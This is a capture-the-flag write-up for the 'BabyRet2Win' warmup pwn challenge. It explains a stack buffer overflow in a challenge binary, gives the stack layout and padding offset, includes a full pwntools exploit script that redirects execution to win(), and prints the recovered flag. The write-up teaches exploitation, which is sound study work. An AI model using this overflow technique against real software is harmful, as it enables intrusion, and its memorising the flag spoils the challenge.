# BabyRet2Win — Warmup (pwn)

> There is a function that gives you the flag. Nobody calls it.

**BabyRet2Win** (id 80, warmup category) is a dynamic pwn challenge reachable at `nc warmup-baby-ret2win.challenges.bsides.shellmates.club 12004`. We are given `dist.zip`, which contains `main.c`, a `Dockerfile` and the `chall` binary. The description sums up the situation perfectly: a `win()` function exists in the binary and prints the flag, but no normal code path calls it. This is the classic **ret2win**: we need to hijack the return address of a vulnerable function to jump into `win()`.

## A binary, and a win function nobody calls

The code in `main.c` boils down to two functions:

```c
static void win(void) {
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

static void vuln(void) {
    char name[32];
    printf("Name: ");
    read(0, name, 0x100);
    puts("Bye.");
}
```

`name` is 32 bytes and `read` reads up to `0x100`: the stack overflow is immediate and straightforward. `win()`, meanwhile, opens `flag.txt`, reads its contents and writes them to stdout before exiting cleanly. So there is no need to build a `system("/bin/sh")` or leak a libc address: we just have to redirect execution into `win()`.

I check the binary's protections with `checksec`:

```text
RELRO: Partial RELRO
Stack: No canary found
NX: Enabled
PIE: No PIE (0x400000)
```

The decisive point is **No PIE**: binary addresses are fixed, so we can call `win` directly without dealing with ASLR. There is no canary either, so there is no value to leak before overwriting the stack.

## Where exactly the overflow lands

I get the function addresses with `nm`:

```text
$ nm -n chall | grep -E ' win| vuln| main'
00000000004011f6 t win
0000000000401267 t vuln
00000000004012af T main
```

Then I disassemble `vuln` to confirm the buffer size:

```bash
objdump -d -M intel chall | sed -n '/<vuln>:/,/<main>:/p'
```

Function `vuln` reserves `0x20` bytes for `name` (`sub rsp,0x20`), then `read` writes into `[rbp-0x20]`. The stack layout is therefore:

```text
rbp-0x20  [ name (32 bytes)             ]
rbp       [ saved rbp (8 bytes)         ]
rbp+0x8   [ return address (8 bytes)    ]
```

So it takes **40 bytes** to reach the return address: 32 to fill `name`, plus 8 to overwrite the saved `rbp`. A classic mistake is to stop at 32 and watch the program crash on a corrupted `rbp` instead of landing in `win`.

![Ghidra — decompilation of the win() function](img/bsides/ghidra-babyret2win.png)

*Ghidra capture: `win()` opens `flag.txt` and sends it to stdout — that is where we need to jump.*

## Building the payload

I overwrite the return address with `win`'s address (`0x4011f6`). I also put a `ret` gadget (`0x40101a`) before `win` to keep the stack aligned on 16 bytes. Locally, both versions work, but the extra `ret` is good practice: some libc functions use `movaps` instructions that crash if `rsp` is misaligned at call time.

The payload looks like this:

```python
b"A" * 32            # fill name
+ p64(0)             # saved rbp (arbitrary value)
+ p64(ret_gadget)    # optional alignment
+ p64(win)           # return address -> win()
```

Concretely, `vuln` ends with `leave` followed by `ret`. The `leave` restores `rbp` and resets `rsp`, then `ret` pops the address at `rbp+8` and jumps to it. Since we replaced that address with `win`'s, execution goes straight into `win`, which opens `flag.txt` and writes it to stdout. The extra `ret` simply pops one more word before entering `win`, which adjusts the stack alignment.

## The exploit script

The script `challenges/warmup/babyret2win/solve.py` automates the exploit. It accepts the `local` argument to run the bundled binary, otherwise it connects to the remote service. The addresses of `win` and the `ret` gadget are resolved from the ELF, then the payload is sent after the `Name: ` prompt.

```python
#!/usr/bin/env python3
from pwn import *
import sys, os

context.log_level = 'info'

os.chdir(os.path.dirname(os.path.abspath(__file__)))
HOST = "warmup-baby-ret2win.challenges.bsides.shellmates.club"
PORT = 12004

def main():
    local = len(sys.argv) > 1 and sys.argv[1] == "local"
    binpath = "./chall" if local else None
    elf = ELF("./chall", checksec=False)
    win = elf.symbols["win"]
    ret = next(elf.search(asm("ret")))
    if local:
        p = process("./chall")
    else:
        p = remote(HOST, PORT)
    p.recvuntil(b"Name: ")
    # name[32] (rbp-0x20), saved rbp 8 octets, puis adresse de retour
    # ret supplémentaire pour aligner la pile (ABI x86-64) avant win
    payload = b"A" * 40 + p64(ret) + p64(win)
    p.send(payload)
    out = p.recvall(timeout=5)
    print(out.decode(errors="replace"))
    m = re.search(rb"shellmates\{[^}]+\}", out)
    if m:
        print("FLAG:", m.group().decode())

if __name__ == "__main__":
    main()
```

When run against the remote service, the script sends 40 bytes of padding followed by the `ret` gadget and `win`'s address. The expected output is:

```text
Bye.
shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}
```

The recovered flag is therefore:

```text
shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}
```
